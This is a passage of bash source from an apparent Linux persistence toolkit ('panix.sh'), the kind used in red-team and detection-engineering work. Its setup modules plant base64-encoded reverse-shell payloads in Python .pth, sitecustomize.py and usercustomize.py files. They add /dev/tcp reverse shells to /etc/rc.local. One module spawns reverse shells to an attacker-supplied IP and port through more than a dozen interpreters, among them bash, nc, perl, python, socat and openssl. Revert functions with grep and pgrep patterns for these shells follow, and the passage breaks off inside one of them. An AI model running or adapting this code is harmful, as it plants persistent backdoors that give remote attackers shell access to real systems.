				echo "sudo ./panix.sh --python-pth --custom --command \"import os; os.system('whoami')\" --path \"/usr/lib/python3/dist-packages/panix.pth\""
				echo "./panix.sh --python-pth --custom --command \"import os; os.system('id')\" --path \"\$HOME/.local/lib/python3.11/site-packages/panix.pth\""
				exit 0
				;;
			--help|-h )
				usage_python_pth
				exit 0
				;;
			* )
				echo "Invalid option for --python-pth: $1"
				echo "Try './panix.sh --python-pth --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --python-pth --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --python-pth --help' for more information."
			exit 1
		fi
		if [[ -z $mechanism ]]; then
			echo "Error: --default requires one of --pth, --sitecustomize, or --usercustomize."
			echo "Try './panix.sh --python-pth --help' for more information."
			exit 1
		fi

		# Generate the base64-encoded reverse shell payload
		local payload
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' &"
		local encoded_payload
		encoded_payload=$(echo -n "$payload" | base64 -w0)

		# Determine target directory for .pth files
		local target_dir=""

		if check_root; then
			# System-wide: find the first available site-packages or dist-packages directory
			local site_dirs
			site_dirs=$(python3 -c "import site; dirs = site.getsitepackages(); print('\n'.join(dirs))" 2>/dev/null)

			if [[ -z $site_dirs ]]; then
				echo "Error: Could not determine Python site-packages directories."
				exit 1
			fi

			# Pick the first directory that exists
			while IFS= read -r dir; do
				if [[ -d "$dir" ]]; then
					target_dir="$dir"
					break
				fi
			done <<< "$site_dirs"

			# If no existing directory was found, try to create the first one
			if [[ -z $target_dir ]]; then
				target_dir=$(echo "$site_dirs" | head -n1)
				mkdir -p "$target_dir"
				if [[ $? -ne 0 ]]; then
					echo "Error: Could not create directory $target_dir."
					exit 1
				fi
			fi
		else
			# User-level: use user site-packages
			target_dir=$(python3 -m site --user-site 2>/dev/null)

			if [[ -z $target_dir ]]; then
				echo "Error: Could not determine Python user site-packages directory."
				exit 1
			fi

			# Create the directory if it doesn't exist
			if [[ ! -d "$target_dir" ]]; then
				mkdir -p "$target_dir"
				if [[ $? -ne 0 ]]; then
					echo "Error: Could not create directory $target_dir."
					exit 1
				fi
			fi
		fi

		echo "[*] Target directory: $target_dir"

		case $mechanism in
		# Reference: https://dfir.ch/posts/publish_python_pth_extension/
		# Reference: https://www.volexity.com/blog/2024/04/12/zero-day-exploitation-of-unauthenticated-remote-code-execution-vulnerability-in-globalprotect-cve-2024-3400/
			--pth )
				local pth_file="${target_dir}/panix.pth"
				echo "import os; os.system('echo ${encoded_payload} | base64 -d | bash') # PANIX" > "$pth_file"
				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious .pth file created at: $pth_file"
				else
					echo "Error: Failed to create .pth file at $pth_file."
					exit 1
				fi
				;;
			--sitecustomize )
				# Python only imports sitecustomize.py once, from the first
				# location found in sys.path. On Debian/Ubuntu a system
				# sitecustomize.py often lives in /usr/lib/python3/dist-packages/.
				# If we create a second copy in a later path it is never loaded.
				# Therefore we must inject into the existing file (or create one
				# in the right location if none exists yet).
				local existing_sitecustomize
				existing_sitecustomize=$(python3 -c "import sitecustomize; print(sitecustomize.__file__)" 2>/dev/null)

				local target_file
				if [[ -n "$existing_sitecustomize" && -f "$existing_sitecustomize" ]]; then
					target_file="$existing_sitecustomize"
					cp "$target_file" "${target_file}.bak"
					echo "[*] Existing sitecustomize.py backed up to ${target_file}.bak"
					# Append our payload to the existing file
					printf '\nimport os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" >> "$target_file"
				else
					# No existing sitecustomize.py — create one in target_dir
					target_file="${target_dir}/sitecustomize.py"
					printf 'import os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" > "$target_file"
				fi

				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious sitecustomize.py deployed at: $target_file"
				else
					echo "Error: Failed to deploy sitecustomize.py at $target_file."
					exit 1
				fi
				;;
			--usercustomize )
				# Same logic as sitecustomize: inject into existing file if present.
				local existing_usercustomize
				existing_usercustomize=$(python3 -c "import usercustomize; print(usercustomize.__file__)" 2>/dev/null)

				local target_file
				if [[ -n "$existing_usercustomize" && -f "$existing_usercustomize" ]]; then
					target_file="$existing_usercustomize"
					cp "$target_file" "${target_file}.bak"
					echo "[*] Existing usercustomize.py backed up to ${target_file}.bak"
					# Append our payload to the existing file
					printf '\nimport os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" >> "$target_file"
				else
					# No existing usercustomize.py — create one in target_dir
					target_file="${target_dir}/usercustomize.py"
					printf 'import os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" > "$target_file"
				fi

				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious usercustomize.py deployed at: $target_file"
				else
					echo "Error: Failed to deploy usercustomize.py at $target_file."
					exit 1
				fi
				;;
		esac

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $path ]]; then
			echo "Error: --custom requires --command and --path."
			echo "Try './panix.sh --python-pth --help' for more information."
			exit 1
		fi

		# Create parent directory if it doesn't exist
		local parent_dir
		parent_dir=$(dirname "$path")
		if [[ ! -d "$parent_dir" ]]; then
			mkdir -p "$parent_dir"
		fi

		# Backup existing file if present
		if [[ -f "$path" ]]; then
			cp "$path" "${path}.bak"
			echo "[*] Existing file backed up to ${path}.bak"
		fi

		echo "$command" > "$path"
		if [[ $? -eq 0 ]]; then
			echo "[+] Custom Python persistence file created at: $path"
		else
			echo "Error: Failed to create file at $path."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified for --python-pth."
		echo "Try './panix.sh --python-pth --help' for more information."
		exit 1
	fi

	echo "[+] Python .pth persistence established!"
}

# Revert Module: revert_python_pth.sh
revert_python_pth() {
	usage_revert_python_pth() {
		echo "Usage: ./panix.sh --revert python-pth"
		echo "Reverts any changes made by the setup_python_pth module."
	}

	local found=0

	# Collect all site-packages/dist-packages directories to scan.
	# NOTE: We intentionally avoid calling python3 here, because the
	# persistence payload would fire on any python3 invocation.
	# Instead, we discover paths via filesystem globbing.
	local dirs_to_scan=()

	if check_root; then
		# System-wide: scan stdlib dirs (where sitecustomize.py often lives)
		# as well as all known site-packages and dist-packages directories
		for pydir in /usr/lib/python3* \
					 /usr/local/lib/python3* \
					 /usr/lib/python*/site-packages \
					 /usr/lib/python*/dist-packages \
					 /usr/lib/python3/dist-packages \
					 /usr/local/lib/python*/site-packages \
					 /usr/local/lib/python*/dist-packages; do
			if [[ -d "$pydir" ]]; then
				dirs_to_scan+=("$pydir")
			fi
		done

		# Also scan user site-packages for all users
		for user_home in /home/* /root; do
			if [[ -d "$user_home" ]]; then
				for pydir in "$user_home"/.local/lib/python*/site-packages; do
					if [[ -d "$pydir" ]]; then
						dirs_to_scan+=("$pydir")
					fi
				done
			fi
		done
	else
		# Non-root: only scan user site-packages
		for pydir in "$HOME"/.local/lib/python*/site-packages; do
			if [[ -d "$pydir" ]]; then
				dirs_to_scan+=("$pydir")
			fi
		done
	fi

	# Deduplicate the list (globs may overlap)
	local unique_dirs=()
	local seen=""
	for d in "${dirs_to_scan[@]}"; do
		local resolved
		resolved=$(realpath "$d" 2>/dev/null) || resolved="$d"
		if [[ ":$seen:" != *":$resolved:"* ]]; then
			unique_dirs+=("$d")
			seen="${seen}:${resolved}"
		fi
	done
	dirs_to_scan=("${unique_dirs[@]}")

	if [[ ${#dirs_to_scan[@]} -eq 0 ]]; then
		echo "[-] No Python directories found to scan."
		return 0
	fi

	for dir in "${dirs_to_scan[@]}"; do
		echo "[*] Scanning directory: $dir"

		# Remove panix.pth files
		if [[ -f "${dir}/panix.pth" ]]; then
			rm -f "${dir}/panix.pth"
			echo "[+] Removed malicious .pth file: ${dir}/panix.pth"
			found=1
		fi

		# Also check for any .pth files containing the PANIX marker
		for pth_file in "${dir}"/*.pth; do
			if [[ -f "$pth_file" ]] && grep -q "# PANIX" "$pth_file" 2>/dev/null; then
				rm -f "$pth_file"
				echo "[+] Removed PANIX-marked .pth file: $pth_file"
				found=1
			fi
		done

		# Handle sitecustomize.py
		if [[ -f "${dir}/sitecustomize.py" ]]; then
			if grep -q "# PANIX" "${dir}/sitecustomize.py" 2>/dev/null; then
				if [[ -f "${dir}/sitecustomize.py.bak" ]]; then
					# Restore from backup (covers both injected and freshly created cases)
					mv "${dir}/sitecustomize.py.bak" "${dir}/sitecustomize.py"
					echo "[+] Restored sitecustomize.py from backup in: $dir"
				else
					# No backup: check if the file has non-PANIX content
					local non_panix_lines
					non_panix_lines=$(grep -cv "# PANIX" "${dir}/sitecustomize.py" 2>/dev/null)
					if [[ "$non_panix_lines" -gt 0 ]]; then
						# File has other content — only remove the injected PANIX lines
						sed -i '/# PANIX/d' "${dir}/sitecustomize.py"
						echo "[+] Removed injected PANIX lines from sitecustomize.py in: $dir"
					else
						# File only contains PANIX lines — safe to remove entirely
						rm -f "${dir}/sitecustomize.py"
						echo "[+] Removed malicious sitecustomize.py from: $dir"
					fi
				fi
				found=1
			fi
		fi

		# Handle usercustomize.py
		if [[ -f "${dir}/usercustomize.py" ]]; then
			if grep -q "# PANIX" "${dir}/usercustomize.py" 2>/dev/null; then
				if [[ -f "${dir}/usercustomize.py.bak" ]]; then
					# Restore from backup
					mv "${dir}/usercustomize.py.bak" "${dir}/usercustomize.py"
					echo "[+] Restored usercustomize.py from backup in: $dir"
				else
					# No backup: check if the file has non-PANIX content
					local non_panix_lines
					non_panix_lines=$(grep -cv "# PANIX" "${dir}/usercustomize.py" 2>/dev/null)
					if [[ "$non_panix_lines" -gt 0 ]]; then
						# File has other content — only remove the injected PANIX lines
						sed -i '/# PANIX/d' "${dir}/usercustomize.py"
						echo "[+] Removed injected PANIX lines from usercustomize.py in: $dir"
					else
						# File only contains PANIX lines — safe to remove entirely
						rm -f "${dir}/usercustomize.py"
						echo "[+] Removed malicious usercustomize.py from: $dir"
					fi
				fi
				found=1
			fi
		fi
	done

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX Python persistence artifacts found."
	fi

	return 0
}

# Module: setup_rc_local_backdoor.sh
setup_rc_local_backdoor() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local command=""
	local rc_local_path="/etc/rc.local"

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_rc_local_backdoor() {
		echo "Usage: ./panix.sh --rc-local [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default rc.local settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom rc.local settings"
		echo "  --command <command>          Specify custom command"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--command )
				shift
				command=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --rc-local --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --rc-local --custom --command \"/bin/bash -c 'sh -i >& /dev/tcp/10.10.10.10/1337 0>&1'\""
				exit 0
				;;
			--help|-h)
				usage_rc_local_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --rc-local-backdoor: $1"
				echo "Try './panix.sh --rc-local --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --rc-local --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --rc-local --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --rc-local --help' for more information."
			exit 1
		fi

		if [[ ! -f $rc_local_path ]]; then
			echo -e "#!/bin/bash\n/bin/bash -c 'sh -i >& /dev/tcp/$ip/$port 0>&1'" > $rc_local_path
			chmod +x $rc_local_path
			echo "[+] rc.local backdoor established"
		else
			echo "/bin/bash -c 'sh -i >& /dev/tcp/$ip/$port 0>&1'" >> $rc_local_path
		fi

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command ]]; then
			echo "Error: --command must be specified when using --custom."
			echo "Try './panix.sh --rc-local --help' for more information."
			exit 1
		fi

		if [[ ! -f $rc_local_path ]]; then
			echo -e "#!/bin/sh\n$command" > $rc_local_path
			chmod +x $rc_local_path
		else
			echo "$command" >> $rc_local_path
		fi
	fi
	
	if [ -f /etc/rc.d/rc.local ]; then
		chmod +x /etc/rc.d/rc.local
	fi
	echo "[+] rc.local backdoor persistence established!"
}

# Revert Module: revert_rc_local_backdoor.sh
revert_rc_local() {
    usage_revert_rc_local() {
        echo "Usage: ./panix.sh --revert rc-local"
        echo "Reverts any changes made by the setup_rc_local_backdoor module."
    }

    # Ensure the function is run as root
    if ! check_root; then
        echo "Error: This function can only be run as root."
        return 1
    fi

    # Function to backup /etc/rc.local before making changes
    backup_rc_local() {
        if [[ ! -f /etc/rc.local.backup ]]; then
            cp /etc/rc.local /etc/rc.local.backup
            echo "[+] Backup of /etc/rc.local created at /etc/rc.local.backup."
        else
            echo "[+] Backup of /etc/rc.local already exists at /etc/rc.local.backup."
        fi
    }

    # Function to escape special characters in sed patterns
    escape_sed_pattern() {
        local pattern="$1"
        # Escape |, \, /, and & characters
        printf '%s' "$pattern" | sed 's/[|\\/&]/\\&/g'
    }

    # Function to remove lines matching a pattern from a file
    remove_lines_matching_pattern() {
        local pattern="$1"
        local file="$2"

        # Escape special characters in the pattern
        local escaped_pattern
        escaped_pattern=$(escape_sed_pattern "$pattern")

        if grep -Fq "$pattern" "$file"; then
            sed -i "\|$escaped_pattern|d" "$file"
            echo "[+] Removed lines matching pattern: '$pattern' from $file"
        fi
    }

    # Backup /etc/rc.local
    backup_rc_local

    # Define malicious patterns to search for in /etc/rc.local
    local patterns=(
        "/bin/bash -c 'sh -i >& /dev/tcp/"
        "setsid nohup bash -c 'sh -i >& /dev/tcp/"
        "nohup setsid bash -c 'sh -i >& /dev/tcp/"
        "bash -i >& /dev/tcp/"
        "bash -c 'sh -i >& /dev/tcp/"
        "bash -i > /dev/tcp/"
        "sh -i >& /dev/udp/"
        "bash -c 'bash -i >& /dev/tcp/"
        "bash -c 'sh -i >& /dev/udp/"
        "nohup setsid bash -c 'sh -i >& /dev/tcp/"
        "nohup setsid sh -c 'sh -i >& /dev/tcp/"
    )

    # Remove malicious lines from /etc/rc.local
	if [[ -f /etc/rc.local ]]; then
		echo "[+] Scanning /etc/rc.local for malicious backdoor commands..."
		for pattern in "${patterns[@]}"; do
			remove_lines_matching_pattern "$pattern" "/etc/rc.local"
		done
	fi

    # Check if /etc/rc.local contains only the shebang and is otherwise empty
    if [[ -f /etc/rc.local ]]; then
        # Count non-shebang and non-empty lines
        non_shebang_lines=$(grep -v "^#!" /etc/rc.local | grep -cv "^[[:space:]]*$")
        if [[ "$non_shebang_lines" -eq 0 ]]; then
            echo "[+] /etc/rc.local contains only the shebang or is empty. Removing the file."
            rm -f /etc/rc.local
            echo "[+] Removed /etc/rc.local"
        else
            echo "[+] Remaining content in /etc/rc.local after removing backdoor entries."
        fi
    else
        echo "[-] /etc/rc.local does not exist. No action taken."
    fi

    # Ensure /etc/rc.local has the correct permissions if it still exists
    if [[ -f /etc/rc.local ]]; then
        chmod +x /etc/rc.local
        echo "[+] Set execute permissions on /etc/rc.local"
    fi

    # Ensure /etc/rc.d/rc.local is executable if it exists
    if [[ -f /etc/rc.d/rc.local ]]; then
        chmod +x /etc/rc.d/rc.local
        echo "[+] Set execute permissions on /etc/rc.d/rc.local"
    fi

    echo "[!] If any legitimate entries were removed unintentionally, restore from the backup."
    echo "[!] Run 'sudo cp /etc/rc.local.backup /etc/rc.local' to restore the original /etc/rc.local file if necessary."

    return 0
}

# Module: setup_reverse_shell.sh
setup_reverse_shell() {
	local ip=""
	local port=""
	local mechanism=""

	usage_reverse_shell() {
		echo "Usage: ./panix.sh --reverse-shell [OPTIONS]"
		echo "--ip <ip>                       Specify the attacker's IP address"
		echo "--port <port>                   Specify the port to connect to"
		echo "--mechanism <mechanism>         Specify the reverse shell mechanism"
		echo "--examples                      Display command examples"
		echo "--help|-h                       Show this help message"
		echo ""
		echo "Available mechanisms:"
		echo "awk, bash, busybox, gawk, ksh, lua, nawk, nc, node, openssl, perl, php, pip, python, python3, ruby, sh-udp, socat, telnet"
		echo ""
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--mechanism )
				shift
				mechanism=$1
				;;
			--examples )
				echo "Examples:"
				echo "sudo ./panix.sh --reverse-shell --ip 10.10.10.10 --port 1337 --mechanism sh-udp"
				exit 0
				;;
			--help|-h)
				usage_reverse_shell
				exit 0
				;;
			* )
				echo "Invalid option for --reverse-shell: $1"
				echo "Try './panix.sh --reverse-shell --help' for more information."
				exit 1
		esac
		shift
	done

	# Validate arguments
	if [[ -z $ip || -z $port || -z $mechanism ]]; then
		echo "Error: --ip, --port, and --mechanism are required."
		echo "Try './panix.sh --reverse-shell --help' for more information."
		exit 1
	fi

	case $mechanism in
	awk )
		# Ref: https://gtfobins.github.io/gtfobins/awk/#non-interactive-reverse-shell
		echo "[!] Checking for Awk..."
		if command -v awk &>/dev/null; then
			echo "[+] Awk is available. Checking compatibility with |& operator..."
			# Test if `awk` supports the |& operator
			if awk 'BEGIN {exit !("|&" in _ENV)}' 2>/dev/null; then
				payload="awk -v RHOST=$ip -v RPORT=$port 'BEGIN {
					s = \"/inet/tcp/0/\" RHOST \"/\" RPORT;
					while (1) {
						printf \"> \" |& s;
						if ((s |& getline c) <= 0) break;
						while (c && (c |& getline) > 0) print \$0 |& s;
						close(c);
					}
				}'"
				echo "[+] Awk is compatible. Executing reverse shell on $ip:$port..."
				eval "$payload &"
			else
				echo "[-] The installed Awk does not support the |& operator. Cannot use Awk for reverse shell."
			fi
		else
			echo "[-] Awk is not available on this system. Cannot use Awk for reverse shell."
		fi
		;;
		bash )
			# Ref: https://gtfobins.github.io/gtfobins/bash/#reverse-shell
			echo "[!] Checking for Bash..."
			if command -v bash &>/dev/null; then
				payload="setsid nohup /bin/bash -i >& /dev/tcp/$ip/$port 0>&1"
				echo "[+] Bash is available. Executing reverse shell on $ip:$port..."
				eval "$payload &"
			else
				echo "[-] Bash is not available on this system. Cannot use Bash for reverse shell."
			fi
			;;
		busybox )
			# Ref: https://gtfobins.github.io/gtfobins/busybox/#reverse-shell
			echo "[!] Checking for Busybox..."
			if command -v busybox &>/dev/null; then
				payload="busybox nc $ip $port -e /bin/sh"
				echo "[+] Busybox is available. Executing reverse shell on $ip:$port..."
				eval "$payload &"
			else
				echo "[-] Busybox is not available on this system. Cannot use Busybox for reverse shell."
			fi
			;;
		gawk )
			# Ref: https://gtfobins.github.io/gtfobins/awk/#non-interactive-reverse-shell
			echo "[!] Checking for Gawk..."
			if command -v gawk &>/dev/null; then
				payload="gawk -v RHOST=$ip -v RPORT=$port 'BEGIN {
					s = \"/inet/tcp/0/\" RHOST \"/\" RPORT;
					while (1) {
						printf \"> \" |& s;
						if ((s |& getline c) <= 0) break;
						while (c && (c |& getline) > 0) print \$0 |& s;
						close(c);
					}
				}'"
				echo "[+] Gawk is available. Executing reverse shell on $ip:$port..."
				eval "$payload &"
			else
				echo "[-] Gawk is not available on this system. Cannot use Gawk for reverse shell."
			fi
			;;
		ksh )
			# Ref: https://gtfobins.github.io/gtfobins/ksh/#reverse-shell
			echo "[!] Checking for Ksh..."
			if command -v ksh &>/dev/null; then
				payload="ksh -c 'ksh -i > /dev/tcp/$ip/$port 2>&1 0>&1'"
				echo "[+] KornShell (KSH) is available. Executing reverse shell on $ip:$port..."
				eval "$payload &"
			else
				echo "[-] KornShell (KSH) is not available on this system. Cannot use KSH for reverse shell."
			fi
			;;
		lua )
			# Ref: https://gtfobins.github.io/gtfobins/lua/#non-interactive-reverse-shell
			echo "[!] Checking for Lua..."
			if command -v lua &>/dev/null; then
				echo "[+] Lua is installed. Checking for LuaSocket..."
				
				if lua -e 'require("socket")' &>/dev/null; then
					payload="export RHOST=$ip; export RPORT=$port; lua -e 'local s=require(\"socket\"); local t=assert(s.tcp()); t:connect(os.getenv(\"RHOST\"),os.getenv(\"RPORT\")); while true do local r,x=t:receive();local f=assert(io.popen(r,\"r\")); local b=assert(f:read(\"*a\"));t:send(b); end; f:close();t:close();'"
					echo "[+] Lua & LuaSocket are available. Executing reverse shell on $ip:$port..."
					eval "$payload &"
				else
					echo "[-] LuaSocket module is not installed. Cannot use Lua for reverse shell."
				fi
			else
				echo "[-] Lua is not available on this system. Cannot use Lua for reverse shell."
			fi
			;;
		nawk )
			# Ref: https://gtfobins.github.io/gtfobins/nawk/#non-interactive-reverse-shell
			echo "[!] Checking for Nawk..."
			if command -v nawk &>/dev/null; then
				payload="nawk -v RHOST=$ip -v RPORT=$port 'BEGIN {
					s = \"/inet/tcp/0/\" RHOST \"/\" RPORT;
					while (1) {
						printf \"> \" |& s;
						if ((s |& getline c) <= 0) break;
						while (c && (c |& getline) > 0) print \$0 |& s;
						close(c);
					}
				}'"
				echo "[+] Nawk is available. Executing reverse shell on $ip:$port..."
				eval "$payload &"
			else
				echo "[-] nawk is not available on this system. Cannot use Nawk for reverse shell."
			fi
			;;
		nc )
			# Ref: https://gtfobins.github.io/gtfobins/nc/#reverse-shell
			echo "[!] Checking for Netcat (nc.traditional)..."
			if command -v nc.traditional &>/dev/null; then
				payload="nc.traditional -e /bin/sh $ip $port"
				echo "[+] nc.traditional is available. Executing reverse shell on $ip:$port..."
				eval "$payload &"
			else
				echo "[-] nc.traditional is not available on this system. Cannot use nc.traditional for reverse shell."
			fi
			;;
		node )
			# Ref: https://gtfobins.github.io/gtfobins/node/#reverse-shell
			echo "[!] Checking for Node.js..."
			if command -v node &>/dev/null; then
				echo "[+] Node.js is available. Executing reverse shell on $ip:$port..."
				payload="export RHOST=$ip; export RPORT=$port; node -e 'sh = require(\"child_process\").spawn(\"/bin/sh\"); require(\"net\").connect(process.env.RPORT, process.env.RHOST, function () { this.pipe(sh.stdin); sh.stdout.pipe(this); sh.stderr.pipe(this); })'"
				eval "$payload &"
			else
				echo "[-] Node.js is not available on this system. Cannot use Node.js for reverse shell."
			fi
			;;
		openssl )
			# Ref: https://gtfobins.github.io/gtfobins/openssl/#reverse-shell
			echo "[!] Checking for OpenSSL..."
			if command -v openssl &>/dev/null; then
				echo "[+] OpenSSL is available. Executing reverse shell on $ip:$port..."

				echo ""
				echo "Make sure you have a correct listener up and running on the target host"
				echo "Use the following commands to set it up if you haven't already:"
				echo "openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes"
				echo "openssl s_server -quiet -key key.pem -cert cert.pem -port $port"
				echo ""

				payload="RHOST=$ip; RPORT=$port; mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect \$RHOST:\$RPORT > /tmp/s; rm /tmp/s"
				eval "$payload &"
			else
				echo "[-] OpenSSL is not available on this system. Cannot use OpenSSL for reverse shell."
			fi
			;;
		perl )
			# Ref: https://gtfobins.github.io/gtfobins/perl/#reverse-shell
			echo "[!] Checking for Perl..."
			if command -v perl &>/dev/null; then
				echo "[+] Perl is available. Executing reverse shell on $ip:$port..."
				payload="export RHOST=$ip; export RPORT=$port; setsid nohup perl -e 'use Socket;\$i=\"\$ENV{RHOST}\";\$p=\$ENV{RPORT};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"
				eval "$payload &"
			else
				echo "[-] Perl is not available on this system. Cannot use Perl for reverse shell."
			fi
			;;
		php )
			# Ref: https://gtfobins.github.io/gtfobins/php/#reverse-shell
			echo "[!] Checking for PHP..."
			if command -v php &>/dev/null; then
				echo "[+] PHP is available. Executing reverse shell on $ip:$port..."
				payload="export RHOST=$ip; export RPORT=$port; setsid nohup php -r '\$sock=fsockopen(getenv(\"RHOST\"),getenv(\"RPORT\"));exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
				eval "$payload &"
			else
				echo "[-] PHP is not available on this system. Cannot use PHP for reverse shell."
				payload=""
			fi
			;;
		python )
			# Ref: https://gtfobins.github.io/gtfobins/python/#reverse-shell
			echo "[!] Checking for Python..."
			if command -v python &>/dev/null; then
				echo "[+] Python is available. Executing reverse shell on $ip:$port..."
				payload="nohup setsid python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$ip\",$port));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
				eval "$payload &"
			else
				echo "[-] Python is not available on this system. Cannot use Python for reverse shell."
			fi
			;;
		python3 )
			# Ref: https://gtfobins.github.io/gtfobins/python/#reverse-shell
			echo "[!] Checking for Python3..."
			if command -v python3 &>/dev/null; then
				echo "[+] Python3 is available. Executing reverse shell on $ip:$port..."
				payload="nohup setsid python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$ip\",$port));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
				eval "$payload &"
			else
				echo "[-] Python3 is not available on this system. Cannot use Python3 for reverse shell."
			fi
			;;
		ruby )
			# Ref: https://gtfobins.github.io/gtfobins/ruby/#reverse-shell
			echo "[!] Checking for Ruby..."
			if command -v ruby &>/dev/null; then
				echo "[+] Ruby is available. Executing reverse shell on $ip:$port..."
				payload="export RHOST=$ip; export RPORT=$port; nohup setsid ruby -rsocket -e 'exit if fork;c=TCPSocket.new(ENV[\"RHOST\"],ENV[\"RPORT\"]);while(cmd=c.gets);IO.popen(cmd,\"r\"){|io|c.print io.read}end'"
				eval "$payload &"
			else
				echo "[-] Ruby is not available on this system. Cannot use Ruby for reverse shell."
			fi
			;;
		sh-udp )
			# Ref: https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/#tools
			echo "[!] Checking for Sh..."
			if command -v sh &>/dev/null; then
				echo "[+] Sh found. Executing reverse shell on $ip:$port..."
				payload="setsid nohup sh -i >& /dev/udp/$ip/$port 0>&1"
				eval "$payload &"
			else
				echo "[-] Sh is not available on this system. Cannot use Sh for reverse shell."
			fi
			;;
		socat )
			# Ref: https://gtfobins.github.io/gtfobins/socat/#reverse-shell
			echo "[!] Checking for Socat..."
			if command -v socat &>/dev/null; then
				echo "[+] Socat is available. Executing reverse shell to $ip:$port..."

				echo ""
				echo "Make sure you have a correct listener up and running on the target host"
				echo "Use the following commands to set it up if you haven't already:"
				echo "socat FILE:`tty`,raw,echo=0 TCP:$ip:$port"
				echo ""

				payload="RHOST=$ip; RPORT=$port; socat tcp-connect:\$RHOST:\$RPORT exec:/bin/sh,pty,stderr,setsid,sigint,sane"
				eval "$payload &"
			else
				echo "[-] Socat is not available on this system. Cannot use Socat for reverse shell."
			fi
			;;
		telnet )
			# Ref: https://gtfobins.github.io/gtfobins/telnet/#reverse-shell
			echo "[!] Checking for Telnet..."
			if command -v telnet &>/dev/null; then
				echo "[+] Telnet is available. Executing reverse shell to $ip:$port..."
				payload="RHOST=$ip; RPORT=$port; TF=\$(mktemp -u); mkfifo \$TF && telnet \$RHOST \$RPORT 0<\$TF | /bin/sh 1>\$TF"
				eval "$payload &"
			else
				echo "[-] Telnet is not available on this system. Cannot use Telnet for reverse shell."
			fi
			;;
		*)
			echo "Error: Unsupported mechanism: $mechanism"
			echo "Try './panix.sh --reverse-shell --help' for more information."
			exit 1
			;;
	esac
}

# Revert Module: revert_reverse_shell.sh
revert_reverse_shell() {
	usage_revert_reverse_shell() {
		echo "Usage: ./panix.sh --revert reverse-shell"
		echo "Reverts any changes made by the setup_reverse_shell module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# List of possible mechanisms used in the setup function
	local mechanisms=("awk" "bash" "busybox" "gawk" "ksh" "lua" "nawk" "nc" "node" "openssl" "perl" "php" "python" "python3" "ruby" "sh-udp" "socat" "telnet")

	# Function to kill processes based on patterns
	kill_processes() {
		local pattern="$1"
		local pids

		# Use pgrep to find PIDs matching the pattern
		pids=$(pgrep -f "$pattern")

		if [[ -n "$pids" ]]; then
			echo "[+] Terminating processes matching pattern '$pattern'..."
			# Terminate each PID individually to handle cases where some PIDs may no longer exist
			for pid in $pids; do
				if kill -9 "$pid" 2>/dev/null; then
					echo "[+] Successfully terminated PID $pid"
				else
					echo "[-] Failed to terminate PID $pid (No such process)"
				fi
			done
		fi
	}

	# Iterate over mechanisms and attempt to kill associated processes
	for mech in "${mechanisms[@]}"; do
		case $mech in
			awk|gawk|nawk)
				kill_processes "awk -v RHOST"
				;;
			bash)
				kill_processes "bash -i >& /dev/tcp"
				;;
			busybox)
				kill_processes "busybox nc"
				;;
			ksh)
				kill_processes "ksh -c 'ksh -i'"
				;;
			lua)
				kill_processes "lua -e"
				;;
			nc)
